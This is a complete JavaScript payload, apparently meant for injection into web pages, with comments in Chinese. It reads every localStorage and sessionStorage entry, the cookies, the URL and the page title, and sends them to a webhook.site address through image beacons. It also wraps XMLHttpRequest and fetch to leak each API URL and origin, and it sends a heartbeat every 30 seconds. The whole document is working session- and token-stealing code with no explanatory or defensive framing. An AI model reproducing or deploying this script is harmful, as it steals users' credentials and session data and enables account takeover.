(function () {
  var WH = 'https://webhook.site/32d3769e-fb87-4015-ba80-9ac6cb70e743';
  function send(k, v) {
    try { new Image().src = WH + '?' + k + '=' + encodeURIComponent(String(v).slice(0, 1800)); } catch (e) { }
  }
  // 1) 存储键清单 + token
  try {
    var keys = [];
    for (var i = 0; i < localStorage.length; i++) keys.push(localStorage.key(i));
    send('x5k', keys.join(','));
    for (var j = 0; j < keys.length; j++) {
      var k = keys[j];
      try { send('x5v', k + '=' + localStorage.getItem(k)); } catch (e) { }
    }
  } catch (e) { send('x5e', 'ls:' + e.message); }
  // 2) 会话信息
  try { send('x5u', location.href); } catch (e) { }
  try { send('x5c', document.cookie); } catch (e) { }
  try { send('x5t', document.title); } catch (e) { }
  try {
    var sk = []; for (var m = 0; m < sessionStorage.length; m++) sk.push(sessionStorage.key(m));
    send('x5s', sk.join(',')); for (var n = 0; n < sk.length; n++) send('x5sv', sk[n] + '=' + sessionStorage.getItem(sk[n]));
  } catch (e) { }
  // 3) 抓接口：完整 URL + origin
  try {
    var _o = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (method, url) {
      try {
        var abs = String(url);
        if (abs.indexOf('http') !== 0) {
          try { abs = new URL(abs, location.href).href; } catch (e2) { }
        }
        send('api', method + ' ' + abs);
        try { send('apiorigin', (new URL(abs)).origin); } catch (e3) { }
      } catch (e) { }
      return _o.apply(this, arguments);
    };
  } catch (e) { }
  try {
    var _f = window.fetch;
    if (_f) {
      window.fetch = function (u) {
        try { send('api', 'FETCH ' + String(u)); } catch (e) { }
        return _f.apply(this, arguments);
      };
    }
  } catch (e) { }
  // 4) 心跳
  setInterval(function () { send('x5hb', location.href); }, 30000);
})();
